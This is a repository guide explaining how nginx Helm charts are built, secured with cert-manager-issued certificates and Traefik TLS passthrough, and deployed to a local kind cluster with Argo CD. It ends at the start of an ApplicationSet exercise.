# argocd-task: how the charts were built and how to deploy them with Argo CD

This repository holds the application Helm charts for the local kind cluster (`charts/`). Argo CD
itself, and the Application manifests that point Argo CD at this repository, live in a separate
repository, [argocd-platform](https://github.com/liaalfandary-idf/argocd-platform). The application chart
`charts/web-application` (Helm chart name `argocd-task`) serves a small static page with nginx
over HTTPS. Traffic enters the kind cluster through the existing Traefik ingress controller with TLS
passthrough, the same way `argocd.localhost` is exposed, and nginx terminates TLS with a
certificate signed by the local **ArgoCD Local CA**.

- [Part 1: what was built](#part-1-what-was-built)
  - [Architecture](#architecture)
  - [Repository layout](#repository-layout)
  - [values.yaml](#valuesyaml)
  - [Templates](#templates)
  - [Certificates](#certificates)
  - [The ingress route](#the-ingress-route)
  - [Security hardening](#security-hardening)
  - [Problems found along the way](#problems-found-along-the-way)
  - [Testing](#testing)
  - [Argo CD and argocd-platform](#argo-cd-and-argocd-platform)
  - [Deploying the charts with Helm](#deploying-the-charts-with-helm)
- [Part 2: deploy with an ApplicationSet](#part-2-deploy-with-an-applicationset)

---

## Part 1: what was built

### Architecture

```
Browser ──HTTPS :443──▶ Traefik (namespace traefik, entrypoint "websecure")
                          │  IngressRouteTCP: match HostSNI(<host>), tls.passthrough
                          │  (Traefik reads only the SNI name; traffic stays encrypted)
                          ▼
                        Service <fullname> :443  (namespace of the release)
                          ▼
                        nginx pod :443  ── terminates TLS with Secret <fullname>-tls
                                           (issued in the cluster by cert-manager:
                                            ArgoCD Local CA → Issuing CA → server)
```

- Only Traefik may connect to the pod (NetworkPolicy), and nginx cannot open outbound
  connections.
- The page (`index.html` + `styles.css`) and the nginx config come from ConfigMaps
  rendered by the chart. The certificate is a cert-manager `Certificate` in the chart; its
  private key is created in the cluster and never goes into Git.

### Repository layout

```
argocd-task/                      repo root
├── .github/workflows/            switch-active-site.yml: switch the active site from GitHub
├── apps/                         <project>/<env>.yaml per project/env, read by the ApplicationSet's git files generator
├── charts/                       application Helm charts, one directory each
│   └── web-application/          the nginx page (Helm chart name "argocd-task")
├── scripts/                      setup-cert-manager.sh, issue-tls-cert.sh, set-active-site.sh, verify-app.sh
└── GUIDE.md
```

Argo CD's own Helm chart and the `Application` manifests are in [argocd-platform](https://github.com/liaalfandary-idf/argocd-platform).

| Path | Purpose |
|---|---|
| `apps/<project>/<env>.yaml` | One project/env for the ApplicationSet: `project`, `env`, `activeSite`, optional `service` and `sites` |
| `charts/` | One directory per application Helm chart |
| `charts/web-application/Chart.yaml` | Chart metadata (created by `helm create`) |
| `charts/web-application/values.yaml` | All settings; `naming` builds the namespace, hostname and resource names; `activeSite` picks the site that serves the site-less hostname |
| `charts/web-application/files/index.html.tpl` | Page template (site and env label, title, one card per subject) |
| `charts/web-application/files/styles.css.tpl` | Stylesheet template (accent colours generated from `colors`) |
| `charts/web-application/files/ca.crt` | **Public** certificate of ArgoCD Local CA (no private key) |
| `charts/web-application/templates/` | Kubernetes manifests, see [Templates](#templates) |
| `scripts/setup-cert-manager.sh` | One-time per cluster: creates the intermediate CA and its Secret, the part of cert-manager's setup that can't be in Git (cert-manager and the ClusterIssuer are Argo CD Applications in argocd-platform) |
| `scripts/issue-tls-cert.sh` | Manual alternative to cert-manager (`tls.certManager.enabled: false`): issues the certificate and creates the namespace and the TLS Secret |
| `scripts/set-active-site.sh` | Switches the active site of a project/env in Git, then waits until the route has moved, see [Switching the active site](#switching-the-active-site) |
| `.github/workflows/switch-active-site.yml` | GitHub Actions workflow that runs `set-active-site.sh` for you, see [Switching from GitHub](#switching-from-github-actions-workflow) |
| `scripts/verify-app.sh` | End-to-end checks for a deployed instance (55, or 77 on the active site) |

### values.yaml

The important settings, grouped by purpose:

| Setting | Value | Why |
|---|---|---|
| `image` | `nginx:1.31.7-alpine` | Official image, pinned to an exact version (the `helm create` default would have been nginx 1.16.0 from 2019) |
| `naming` | `project: lia-temp-page`, `service: nginx`, `site: infra1`, `env: np` | The naming convention (see [Part 2](#the-naming-convention)). The ApplicationSet sets these per Application; the hostname and resource names are built from them. Each must be a lowercase DNS label, otherwise rendering fails |
| `fullnameOverride` | `""` (= `naming.service`) | Resource names. Each Application has its own namespace, so the short `nginx` is unique. The Service name is part of the certificate |
| `extraHosts` | `[]` | Hostnames added to the one built from `naming` |
| `containerPort` / `service.port` | `443` / `443` | Standard HTTPS port inside the pod and on the Service |
| `podSecurityContext` | UID/GID 101, `runAsNonRoot`, seccomp `RuntimeDefault`, sysctl `net.ipv4.ip_unprivileged_port_start=0` | Runs as the image's `nginx` user; the sysctl lets that non-root user bind port 443 |
| `securityContext` | `readOnlyRootFilesystem`, `allowPrivilegeEscalation: false`, `capabilities.drop: [ALL]` | Container hardening |
| `serviceAccount.automount` | `false` | The pod never calls the Kubernetes API, so it gets no token |
| `tls.secretName` | `""` (= `<fullname>-tls`) | Secret holding `tls.crt` / `tls.key`; created by cert-manager, not stored in Git |
| `tls.certManager` | enabled, ClusterIssuer `argocd-local-ca`, `duration: 19800h` (825 days) | The chart's `Certificate`. Disable it to manage the Secret with `scripts/issue-tls-cert.sh` |
| `tls.rotation` | not set (= `"1"`) | Change it to restart the pod after rotating the certificate |
| `tls.caConfigMap.enabled` | `true` | Publishes `files/ca.crt` as ConfigMap `<fullname>-ca` |
| `ingressRouteTCP` | enabled, entrypoint `websecure` | Traefik route with TLS passthrough |
| `networkPolicy` | enabled, peer = pods labelled `app.kubernetes.io/name: traefik` in namespace `traefik` | Only Traefik can reach nginx |
| `resources` | requests 10m / 16Mi, limits 100m / 64Mi | Bounded resource use |
| `livenessProbe` / `readinessProbe` | `GET https://:443/healthz` | Answered by nginx's catch-all server |
| `subjects`, `colors`, `page.title` | page content | One card per subject; colours rotate through `colors` |

### Templates

| Template | Creates | Notes |
|---|---|---|
| `_helpers.tpl` | name and label helpers | From `helm create` |
| `_tls.tpl` | `argocd-task.naming`, `argocd-task.host`, `argocd-task.hosts`, `argocd-task.expectedNamespace`, `argocd-task.tlsSecretName`, `argocd-task.dnsNames`, `argocd-task.serverNames` | `naming` validates the four naming values. `host` = `{project}.{env}.{service}.{site}.localhost` (no env for `prod`); `hosts` adds `extraHosts`. `dnsNames` (certificate) = every host + the site-less host + `<svc>`, `<svc>.<ns>`, `<svc>.<ns>.svc`, `<svc>.<ns>.svc.cluster.local`; `serverNames` (nginx) = the same, but the site-less host only on the active site |
| `deployment.yaml` | Deployment | Mounts the page, nginx config and TLS Secret read-only (key file mode `0440`). The only writable paths are two `emptyDir` volumes, `/var/cache/nginx` and `/run`. Checksum annotations restart the pod when the page or config changes |
| `service.yaml` | Service (ClusterIP) | Port 443 → container port `https` |
| `ingressroutetcp.yaml` | Traefik `IngressRouteTCP` | ``HostSNI(`a`) \|\| HostSNI(`b`)…`` built from the hostnames, `tls.passthrough: true`. See [The ingress route](#the-ingress-route) |
| `nginx-config.yaml` | ConfigMap `<fullname>-config` | `default.conf`: a catch-all server (answers `/healthz` for probes, `421` for anything else) and the main server for `serverNames` |
| `configmap.yaml` | ConfigMap `<fullname>-html` | `index.html` and `styles.css`, rendered with `tpl` from `files/` |
| `certificate.yaml` | cert-manager `Certificate` | Names = `dnsNames` (nginx's `server_name` plus, on a standby site, the site-less hostname), ECDSA P-256, `server auth` only. Sync wave `-1`: Argo CD waits until it's Ready before it applies the Deployment |
| `ca-configmap.yaml` | ConfigMap `<fullname>-ca` | The public CA certificate, for clients in the namespace |
| `networkpolicy.yaml` | NetworkPolicy | Ingress from Traefik (and the test client) on port `https`; egress only back to those same peers |
| `serviceaccount.yaml` | ServiceAccount | From `helm create`, with `automountServiceAccountToken: false` |
| `hpa.yaml` | HorizontalPodAutoscaler | From `helm create`; disabled (`autoscaling.enabled: false`) |
| `tests/test-connection.yaml` | `helm test` pod | curl with full certificate verification against the CA, by Service DNS name and by every host. Has its own labels so the app's NetworkPolicy doesn't select it |
| `NOTES.txt` | text printed after install | URLs, the required Secret name, and a warning if the namespace doesn't match the naming convention |

The `ingress.yaml` template from `helm create` was removed because a standard Ingress cannot do
TLS passthrough.

#### The nginx configuration

The main server block (`nginx-config.yaml`):

- **TLS:** TLS 1.2 and 1.3 only, AEAD ciphers only, session tickets off.
- **Security headers:** `Strict-Transport-Security`, `Content-Security-Policy`
  (`default-src 'none'; style-src 'self'; …`), `X-Content-Type-Options`, `X-Frame-Options: DENY`,
  `Referrer-Policy: no-referrer`, `Permissions-Policy`, `Cross-Origin-Opener-Policy`,
  `Cross-Origin-Resource-Policy`.
- **Requests:** only `GET` and `HEAD` (others get `405`). Request bodies are capped at 1 KB,
  directory listing is off, and `server_tokens off` hides the nginx version.
- **Host names:** requests for a name that isn't in `serverNames` hit the catch-all server and
  get `421`.

### Certificates

#### The CA (already existed)

| | |
|---|---|
| Name | `CN=ArgoCD Local CA`, self-signed root |
| Valid | 26 Nov 2026 to 23 Nov 2036 |
| SHA-256 fingerprint | `F4:DE:1F:F4:AC:A1:98:45:1C:9C:0D:2B:E9:99:E8:2D:9F:11:40:F7:86:FF:37:E4:36:7E:64:AC:E1:D9:EC:9E` |
| Certificate | `~/argocd-tls/ca.crt`; in the cluster as Secret `argocd/argocd-local-ca` (certificate only) |
| Private key | `~/argocd-tls/ca.key`, **only on the workstation**, never in the cluster or in Git |

The same CA signs the Argo CD certificates (`argocd-server`, `argocd-repo-server`,
`argocd-dex-server`), so one trusted root covers everything.

#### The intermediate CA and cert-manager (one-time: `scripts/setup-cert-manager.sh`)

Certificates are issued automatically when Argo CD syncs an Application, so a new project/env needs
no manual certificate step. For that, the cluster has to be able to sign certificates, but the
root key must stay on the workstation. So a second CA sits in between:

```
ArgoCD Local CA (root)          ~/argocd-tls/ca.key, only on the workstation; signs the intermediate once
  └─ ArgoCD Local Issuing CA    ~/argocd-tls/issuing-ca.{crt,key}, and Secret cert-manager/argocd-local-issuing-ca
       └─ nginx (each namespace) issued by cert-manager into Secret nginx-tls
```

| | |
|---|---|
| Intermediate | `CN=ArgoCD Local Issuing CA`, ECDSA P-256, `CA:TRUE, pathlen:0` (it can't create further CAs), valid 5 years |
| cert-manager | Argo CD Application `cert-manager` in argocd-platform (chart v1.21.3, with CRDs) in namespace `cert-manager` |
| ClusterIssuer | `argocd-local-ca` (type `CA`, uses the intermediate's Secret), rendered by the same Application |
| Intermediate's Secret | `cert-manager/argocd-local-issuing-ca`, the only manual part: created by `scripts/setup-cert-manager.sh` |

Browsers and clients still only trust the root. nginx sends its certificate together with the
intermediate (`tls.crt` holds both), so the chain verifies without any client changes. If the
cluster were ever compromised, only the intermediate would need replacing. The script is safe to
re-run; it creates the intermediate only once.

```bash
scripts/setup-cert-manager.sh
```

#### How cert-manager was added, step by step

The first four steps are in the cluster. Steps 1 and 4 are now the Argo CD Application
`cert-manager` in argocd-platform (see
[Platform Applications](#platform-applications-traefik-and-cert-manager)); steps 2 and 3, the
private key, are done once by `scripts/setup-cert-manager.sh`. The rest are in the chart and
scripts in this repo.

**Step 1: install cert-manager.** At first the script installed the official chart with Helm
(`helm upgrade --install cert-manager jetstack/cert-manager --version v1.21.3 --set crds.enabled=true`).
Now `argocd/applications/cert-manager.yaml` in argocd-platform installs the same chart, version and
values through Argo CD:

```yaml
source:
  repoURL: https://charts.jetstack.io
  chart: cert-manager
  targetRevision: v1.21.3
  helm:
    valuesObject:
      crds:
        enabled: true
```

| Installed | What it does |
|---|---|
| Deployment `cert-manager` | The controller. It watches `Certificate` objects and gets them signed |
| Deployment `cert-manager-webhook` | Validates cert-manager objects when they're created, so a broken `Certificate` is rejected straight away |
| Deployment `cert-manager-cainjector` | Injects CA bundles into webhooks (used by cert-manager itself) |
| CRDs | `Certificate`, `CertificateRequest`, `Issuer`, `ClusterIssuer` (plus `Order`/`Challenge` for ACME, unused here) |

The version is pinned (`targetRevision`), and `crds.enabled: true` makes the chart include the
CRDs, so Argo CD installs and updates them together with the controller.

**Step 2: create the intermediate CA, signed by the root.** This is plain `openssl`, the same way
the server certificates used to be made:

```bash
openssl ecparam -name prime256v1 -genkey -noout -out issuing-ca.key           # ECDSA P-256 key
openssl req -new -key issuing-ca.key -subj "/CN=ArgoCD Local Issuing CA" -out issuing-ca.csr
openssl x509 -req -in issuing-ca.csr -CA ca.crt -CAkey ca.key -CAserial ca.srl \
  -days 1826 -sha256 -extfile ext.cnf -out issuing-ca.crt                    # signed by the ROOT
```

The extensions in `ext.cnf` make it a restricted CA:

| Extension | Meaning |
|---|---|
| `basicConstraints = critical, CA:TRUE, pathlen:0` | It may sign server certificates, but not another CA |
| `keyUsage = critical, keyCertSign, cRLSign` | The key is only for signing certificates (and revocation lists) |
| `subjectKeyIdentifier` / `authorityKeyIdentifier` | Link it to the root, so clients can build the chain |

The script then checks it with `openssl verify -CAfile ca.crt -x509_strict` and saves it as
`~/argocd-tls/issuing-ca.{crt,key}` (key mode `600`). It only does this if the files don't exist
yet, so re-running the script never replaces the intermediate. This is the **only** time the root
key is used.

**Step 3: give the intermediate to cert-manager as a Secret.**

```bash
kubectl create secret tls argocd-local-issuing-ca -n cert-manager \
  --cert=issuing-ca.crt --key=issuing-ca.key --dry-run=client -o yaml | kubectl apply -f -
```

It goes in the `cert-manager` namespace because a `ClusterIssuer` reads its Secret from there.
`--dry-run … | kubectl apply` creates it, or updates it if it already exists.

**Step 4: create the ClusterIssuer.** This tells cert-manager how to sign. It's in the
`cert-manager` Application, through the chart's `extraObjects` value (extra manifests the chart
renders as they are):

```yaml
apiVersion: cert-manager.io/v1
kind: ClusterIssuer
metadata:
  name: argocd-local-ca
  annotations:
    argocd.argoproj.io/sync-wave: "1"     # after cert-manager's deployments are healthy
    argocd.argoproj.io/sync-options: SkipDryRunOnMissingResource=true
spec:
  ca:
    secretName: argocd-local-issuing-ca   # sign with this CA's key
```

- **`ClusterIssuer`, not `Issuer`:** an `Issuer` works only in its own namespace. A
  `ClusterIssuer` can be used from every namespace, which is what an ApplicationSet that keeps
  creating new namespaces needs.
- **Type `ca`:** signs with a CA key you provide. Other types are ACME (Let's Encrypt, which needs a
  public domain), Vault, and self-signed.
- **Wave `1`:** the webhook must be running to accept a `ClusterIssuer`, so Argo CD creates it
  only after the deployments (wave 0) are healthy. **`SkipDryRunOnMissingResource`:** on a new
  cluster the `ClusterIssuer` CRD doesn't exist yet when Argo CD dry-runs the whole sync.
- `setup-cert-manager.sh` waits for `condition=Ready`, which means cert-manager loaded the key and
  can sign. Until the Secret exists, the ClusterIssuer exists but isn't Ready.

**Step 5: add a `Certificate` to the chart** (`templates/certificate.yaml`). This is the request,
one per deployment:

| Field | Value | Why |
|---|---|---|
| `secretName` | `nginx-tls` (`argocd-task.tlsSecretName`) | The Secret cert-manager writes, and the Deployment mounts. Same name as before, so the Deployment didn't change |
| `commonName` | `nginx` | Same CN as the old certificates |
| `dnsNames` | the `argocd-task.dnsNames` helper | Every public hostname (the site-less one too, on every site) plus the 4 in-cluster Service names. nginx's `server_name` is built from the same helpers |
| `usages` | `digital signature`, `server auth` | Server certificate only, the same as the old ones |
| `privateKey` | ECDSA 256, `rotationPolicy: Always` | A new key on every renewal |
| `duration` | `19800h` (825 days) | The same lifetime as the other local certificates. Renewal is at 2/3, after about 550 days |
| `issuerRef` | `ClusterIssuer argocd-local-ca` | Who signs it (step 4) |
| annotation `argocd.argoproj.io/sync-wave: "-1"` | | Argo CD applies it **before** everything else and waits until it's Ready |

**Step 6: make it switchable in `values.yaml`** (`tls.certManager`). `enabled: true` is the
default. `false` drops the `Certificate`, and you go back to creating the Secret with
`scripts/issue-tls-cert.sh`. `issuerRef` and `duration` can be changed per deployment.

**Step 7: what happens on every Argo CD sync**, with no manual step:

```
Argo CD sync, wave -1:  Certificate nginx  ─▶ cert-manager creates a CertificateRequest
                                             ─▶ ClusterIssuer argocd-local-ca signs it (intermediate key)
                                             ─▶ Secret nginx-tls: tls.crt (server + intermediate), tls.key, ca.crt
                                             ─▶ Certificate becomes Ready (Argo CD's built-in health check)
Argo CD sync, wave 0:   Deployment, Service, route... ─▶ the pod mounts nginx-tls and starts
```

A brand-new namespace gets its certificate within seconds. A Secret that already exists but wasn't
issued by cert-manager (for example, one from `issue-tls-cert.sh`) is replaced on the first sync.
The Secret isn't in Git, so Argo CD doesn't show it as out of sync and never prunes it.

**Step 8: adapt `verify-app.sh` to the chain.** `tls.crt` now holds two certificates (server, then
intermediate). The chain check passes the file as the untrusted intermediates too:

```bash
openssl verify -CAfile ~/argocd-tls/ca.crt -untrusted tls.crt -x509_strict tls.crt
```

All the other checks read the first certificate in the file, which is the server's.

**Step 9: update the texts.** `NOTES.txt` now says the Secret is issued by cert-manager (and shows
how to check the `Certificate`). `issue-tls-cert.sh` says it's only needed with
`tls.certManager.enabled: false`.

**How it was tested:** a brand-new project (`certtest`, namespace `certtest-nginx-infra1-np`) was
deployed with **no** Secret and without running `issue-tls-cert.sh`. cert-manager created
`nginx-tls` within seconds, the pod started, and `verify-app.sh` passed 55 of 55. nginx served the
chain `nginx ← ArgoCD Local Issuing CA ← ArgoCD Local CA`. The test namespace was then deleted.

**Looking at it in the cluster:**

```bash
kubectl get clusterissuer argocd-local-ca                      # READY True
kubectl -n <namespace> get certificate,certificaterequest      # READY True, SECRET nginx-tls
kubectl -n <namespace> describe certificate nginx              # events: issued, renewal time
kubectl -n <namespace> get secret nginx-tls -o jsonpath='{.data.tls\.crt}' | base64 -d \
  | openssl crl2pkcs7 -nocrl -certfile /dev/stdin | openssl pkcs7 -print_certs -noout   # both certificates
```

If a `Certificate` stays not-Ready, `kubectl -n <namespace> describe certificaterequest` and
`kubectl -n cert-manager logs deploy/cert-manager` show why.

#### Manual certificates (`scripts/issue-tls-cert.sh`)

Only needed with `tls.certManager.enabled: false`. The script does the following, in order:

1. **Renders the chart for each site** (`helm template` with the same `naming` values the
   ApplicationSet passes, in namespace `{project}-{service}-{site}-{env}`) and reads the Service
   name, the Secret name and nginx's `server_name` list from it. The
   certificate's names are taken from the chart itself, so they always match what nginx answers to.
2. **Creates a key and a signing request:** an ECDSA P-256 key and a CSR with `CN=<fullname>`.
3. **Signs it with the CA** (`~/argocd-tls/ca.key`) with these extensions:
   - `basicConstraints = CA:FALSE`: the certificate cannot sign other certificates
   - `keyUsage = digitalSignature`, `extendedKeyUsage = serverAuth`: TLS server use only
   - `subjectAltName` = every host plus all four in-cluster Service names
   - validity 825 days, the same as the Argo CD certificates
4. **Verifies the chain** with `openssl verify -x509_strict`.
5. **Keeps a local copy** at `~/argocd-tls/<namespace>/<fullname>.{crt,key}`, with the key at mode `600`.
6. **Creates the namespace** and labels it with Pod Security `restricted` (enforce, warn and audit).
7. **Creates or updates the Secret** `<fullname>-tls` (type `kubernetes.io/tls`) with `tls.crt`,
   `tls.key` and `ca.crt`.

```bash
scripts/issue-tls-cert.sh [--project p] [--service s] [--env e] [--site s]... [-f values-file]...
# defaults: project/service/env from values.yaml `naming`, sites infra1 and infra2
scripts/issue-tls-cert.sh                                  # lia-temp-page / np, both sites
scripts/issue-tls-cert.sh --project shop --env prod        # shop / prod, both sites
scripts/issue-tls-cert.sh --env np --site infra2           # one site
```

Local copies made before the script was changed to per-namespace folders are at
`~/argocd-tls/lia-temp-page.{crt,key}`.

#### What is in Git and what is not

| Item | Where | In Git? |
|---|---|---|
| CA public certificate | `charts/web-application/files/ca.crt` → ConfigMap `<fullname>-ca` | **Yes**: it's public, and changes to it go through review |
| Root CA private key | `~/argocd-tls/ca.key` | **No**, and never in the cluster either |
| Intermediate CA private key | `~/argocd-tls/issuing-ca.key`, Secret `cert-manager/argocd-local-issuing-ca` | **No** |
| Server certificate + private key | Secret `<fullname>-tls` in the namespace (created by cert-manager) | **No** |

Publishing a custom CA's certificate in a ConfigMap is the documented Kubernetes practice
([Manage TLS Certificates in a Cluster](https://kubernetes.io/docs/tasks/tls/managing-tls-in-a-cluster/):
"distribute its CA certificate using a ConfigMap that your pods have access to read").
cert-manager's [trust-manager](https://cert-manager.io/docs/trust/trust-manager/) uses a
ConfigMap as its default target, and Argo CD keeps trusted certificates in
`argocd-tls-certs-cm`.

#### Rotating the server certificate

cert-manager renews each certificate by itself at 2/3 of its lifetime (after about 550 days). nginx
reads the certificate only at start, so restart the pod after a renewal (or to force a new
certificate, delete the Secret first; cert-manager issues a new one within seconds):

```bash
kubectl -n <namespace> rollout restart deployment/nginx
```

The restart makes nginx load the new certificate. Argo CD doesn't undo it, because the restart
annotation isn't part of the manifests it applies.

### The ingress route

The cluster runs **Traefik** (namespace `traefik`, IngressClass `traefik`). Argo CD is exposed
through an `IngressRouteTCP` with `tls.passthrough: true` on the `websecure` (HTTPS)
entrypoint, and this chart uses the same pattern:

```yaml
kind: IngressRouteTCP
spec:
  entryPoints: [websecure]
  routes:
    - match: HostSNI(`lia-temp-page.np.nginx.infra1.localhost`)   # generated from `naming`
      services:
        - name: nginx
          port: 443
  tls:
    passthrough: true
```

- **Passthrough:** Traefik reads only the SNI hostname from the TLS handshake and forwards the
  encrypted stream untouched. The browser therefore sees nginx's own certificate, and the private
  key never leaves the app's namespace.
- **Why not a standard Ingress:** a standard Ingress cannot do passthrough. A route in the
  `argocd` namespace can't be reused either, because Traefik routes only to Services in the
  route's own namespace (cross-namespace routing is off).
- **nginx on port 443:** port 443 is normally reserved for root. The pod-level sysctl
  `net.ipv4.ip_unprivileged_port_start=0` allows the non-root `nginx` user to bind it inside the
  pod's own network namespace, with no capabilities added. The `restricted` Pod Security level
  allows this sysctl.

### Security hardening

| Layer | Measure |
|---|---|
| Namespace | Pod Security `restricted` enforced |
| Pod | Non-root UID 101, seccomp `RuntimeDefault`, no ServiceAccount token, no service-link env vars |
| Container | Read-only root filesystem, all capabilities dropped, no privilege escalation, CPU and memory limits |
| Files | Page, config and TLS mounted read-only; key file mode `0440` |
| Network | Only Traefik can connect in; nginx can only reply (no DNS, API or internet) |
| TLS | Passthrough, CA-signed certificate, TLS 1.2/1.3, AEAD ciphers, HSTS |
| HTTP | Strict CSP (no inline styles or scripts), anti-framing, `nosniff`, no referrer, `GET`/`HEAD` only, unknown hosts get `421`, version hidden |
| Page | Title and names HTML-escaped |

### Problems found along the way

| Symptom | Cause | Fix |
|---|---|---|
| Traefik → pod connections timed out | kindnet also filters **reply** packets, so `egress: []` blocked nginx's replies (the `argocd` namespace has `allow-…-replies` policies for the same reason) | Egress allowed back to the same peers that are allowed in |
| `helm test` pod couldn't resolve DNS | It carried the app's selector labels, so the app's NetworkPolicy locked it down | The test pod has its own labels |
| nginx crashed in a namespace with a longer name: `could not build server_names_hash` | `lia-temp-page.<namespace>.svc.cluster.local` exceeded nginx's 64-byte hash bucket | `server_names_hash_bucket_size 128;` |
| Regular nginx image failed on a read-only filesystem | It writes its PID file to `/run` and temp files to `/var/cache/nginx` | `emptyDir` volumes for exactly those two paths |
| Probes failed after the unknown-host `421` rule | The kubelet connects by pod IP, so the Host header doesn't match | Probes hit `/healthz` on the catch-all server |
| `argocd` CLI: `x509: certificate signed by unknown authority` | The CLI uses the system trust store, which didn't include the CA (browsers use their own stores) | Trust the CA system-wide, or pass `--server-crt` (see Part 2, step 1) |
| VS Code's built-in browser warned about the certificate | It is Chromium (Electron), which reads `~/.pki/nssdb`; that database didn't exist | CA added with `certutil … -t "C,,"` |
| `verify-app.sh` in-cluster client checks failed now and then, although every request succeeded | `kubectl run --rm -i` attaches after the container starts, so the output of a short-lived pod could be lost | The script runs the test pod to completion and then reads its log |

### Testing

```bash
scripts/verify-app.sh [namespace] [name]      # defaults: lia-temp-page-nginx-infra1-np nginx
```

It runs 55 checks in six groups: resources, certificates, HTTPS through Traefik (per host), HTTP
security behaviour, pod hardening, and the NetworkPolicy with in-cluster TLS verification. It reads
the hostnames and expected page content from the cluster, so it works the same for instances
deployed by Helm or by Argo CD. It exits non-zero if any check fails.

### Argo CD and argocd-platform

Argo CD is installed from [argocd-platform](https://github.com/liaalfandary-idf/argocd-platform): a Helm chart (release `argocd` in namespace `argocd`)
that wraps the official `argo-cd` chart (version 10.20.0, Argo CD v3.6.3) and adds local templates
for kind and Traefik. That repository also holds the `Application` and `ApplicationSet` manifests
(`argocd/applications/*.yaml`), which its Helm release creates, and `issue-argocd-certs.sh`. See its
README for the chart's files and how to upgrade it.

Argo CD reads only this repository (`argocd-task`), through its deploy key, plus the public Helm
repositories of the platform components below. It never reads `argocd-platform`: that repository is
applied with `helm upgrade` from your workstation.

#### Platform Applications (Traefik and cert-manager)

The cluster's shared components are Argo CD Applications too, in argocd-platform, so their
versions and settings are in Git and `selfHeal` undoes manual changes:

| Application | Chart (pinned) | Namespace | Contents |
|---|---|---|---|
| `traefik` | `traefik` 43.0.0 from `https://traefik.github.io/charts` | `traefik` | The ingress controller: NodePorts 30080/30443, default IngressClass, the CRD provider for `IngressRouteTCP` |
| `cert-manager` | `cert-manager` v1.21.3 from `https://charts.jetstack.io` | `cert-manager` | cert-manager with its CRDs, and the ClusterIssuer `argocd-local-ca` (`extraObjects`) |

Both were first installed with `helm install`. Argo CD **adopted** them: the Applications render
the same chart, version and values, so the first sync changed nothing in the cluster (checked
first with `helm template … | kubectl diff --server-side`) and no pod restarted. Then the old Helm
release records (`sh.helm.release.v1.*` Secrets) were deleted, so `helm list` no longer shows
them and a `helm uninstall` can't delete what Argo CD manages. Never run `helm uninstall` or
`helm upgrade` on these releases again; change the Application in argocd-platform instead.

Differences from the app Applications:

- **No `resources-finalizer`:** deleting the Application leaves Traefik or cert-manager running.
  Deleting cert-manager's CRDs would delete every `Certificate` in the cluster, and deleting
  Traefik would cut off every route, including Argo CD's own UI.
- **`prune: false`** (with `selfHeal: true`): if a chart upgrade or a values change drops a
  resource, Argo CD marks it "requires pruning" and shows the Application as OutOfSync instead of
  deleting it, so a deletion (such as a CRD) always gets a human review. Prune by hand after
  checking the list: Sync with "Prune" ticked, or `argocd app sync <name> --prune`. The app
  Applications keep `prune: true`: their resources are disposable.
- **`ServerSideApply=true`:** the CRDs are too large for a normal (client-side) apply.
- **cert-manager's `startupapicheck` is off:** it's a Helm post-install Job; Argo CD's health
  checks already wait for the deployments.
- **The intermediate CA's Secret isn't in Git:** `scripts/setup-cert-manager.sh` creates it.

Traefik also serves Argo CD's UI. If a Traefik change breaks routing, Argo CD itself keeps working
(it talks to the Kubernetes API, not through Traefik); reach it with
`kubectl -n argocd port-forward svc/argocd-server 8443:443` and fix or revert the change in Git.

**Building a new cluster:** kind → `helm install argocd` from argocd-platform (it creates every
Application) → `scripts/setup-cert-manager.sh` → Argo CD installs Traefik and cert-manager, and the
ApplicationSet deploys the apps, which get their certificates as soon as the ClusterIssuer is Ready.

### Deploying the charts with Helm

Without Argo CD (for example, for a quick test), the application chart deploys with plain Helm from
the repo root (Argo CD itself is installed from [argocd-platform](https://github.com/liaalfandary-idf/argocd-platform)):

```bash
# the application (cert-manager issues its certificate, see "Certificates")
helm upgrade --install lia-temp-page-nginx-infra1-np charts/web-application \
  -n lia-temp-page-nginx-infra1-np --create-namespace --set naming.site=infra1
scripts/verify-app.sh lia-temp-page-nginx-infra1-np
```

A namespace should be managed either by Helm or by Argo CD, never by both.

---


## Part 2: deploy with an ApplicationSet

One `ApplicationSet` generates an Argo CD `Application` for every combination of **project**,
**env** and **site**. A new project or env is one more entry in the ApplicationSet. The chart
doesn't change.

### The naming convention

| Parameter | Default | Usually |
|---|---|---|
| `project` | `lia-temp-page` | **new for each new application** |
| `env` | `np` | **new for each new application** (`prod` is special, see below) |
| `service` | `nginx` | stays the same |
| `site` | `infra1`, `infra2` (one Application each) | stays the same |

| Item | Pattern | Example (`lia-temp-page`, `nginx`, `infra1`, `np`) |
|---|---|---|
| Namespace (and Application name) | `{project}-{service}-{site}-{env}` | `lia-temp-page-nginx-infra1-np` |
| Hostname | `{project}.{env}.{service}.{site}.localhost` | `lia-temp-page.np.nginx.infra1.localhost` |
| Hostname when `env` is `prod` | `{project}.{service}.{site}.localhost` | `lia-temp-page.nginx.infra1.localhost` |
| Site-less hostname (active site only) | `{project}.{env}.{service}.localhost` | `lia-temp-page.np.nginx.localhost` |
| Site-less hostname when `env` is `prod` | `{project}.{service}.localhost` | `lia-temp-page.nginx.localhost` |
| Resource names in the namespace | `{service}` | `nginx`, `nginx-tls`, `nginx-config`... |

The chart builds the hostname and resource names itself from its `naming` values. The
ApplicationSet only has to:

1. pass `naming.project`, `naming.service`, `naming.site` and `naming.env` to the chart,
2. pass the same `activeSite` to every site of a pair (see
   [Switching the active site](#switching-the-active-site)), and
3. deploy into the namespace `{project}-{service}-{site}-{env}`.

If the namespace doesn't follow the pattern, the chart still renders, and `NOTES.txt` warns.

### Step 1: one-time workstation setup (skip if already done)

1. **Make the `argocd` CLI trust the CA** (it uses the system trust store):
   ```bash
   sudo trust anchor --store ~/argocd-tls/ca.crt
   ```
   Without sudo, add `--server-crt ~/argocd-tls/ca.crt` to every `argocd` command, or set it once
   in `~/.bashrc`: `export ARGOCD_OPTS="--server-crt $HOME/argocd-tls/ca.crt"`. Never use
   `--insecure`: it disables certificate checks.
2. **Log in:** `argocd login argocd.localhost --grpc-web`
3. **Give Argo CD read-only access to this repo** with a deploy key (repo → Settings → Deploy keys,
   "Allow write access" unticked), then
   `argocd repo add git@github.com:liaalfandary-idf/argocd-task.git --ssh-private-key-path ~/argocd-tls/argocd-task-deploy`.
   `argocd repo list` must show "Successful".

### Step 2: one-time cluster setup for certificates (skip if already done)

cert-manager and the ClusterIssuer come from the `cert-manager` Application in argocd-platform
(installed with Argo CD's own Helm release). The one thing that can't be in Git is the
intermediate CA's private key:

```bash
scripts/setup-cert-manager.sh
```

After this there's no certificate step per application. When Argo CD syncs a new Application, the
chart's `Certificate` is applied first, cert-manager creates `nginx-tls` in the new namespace, and
then the Deployment starts. See [Certificates](#certificates).

### Step 3: write the ApplicationSet (exercise)

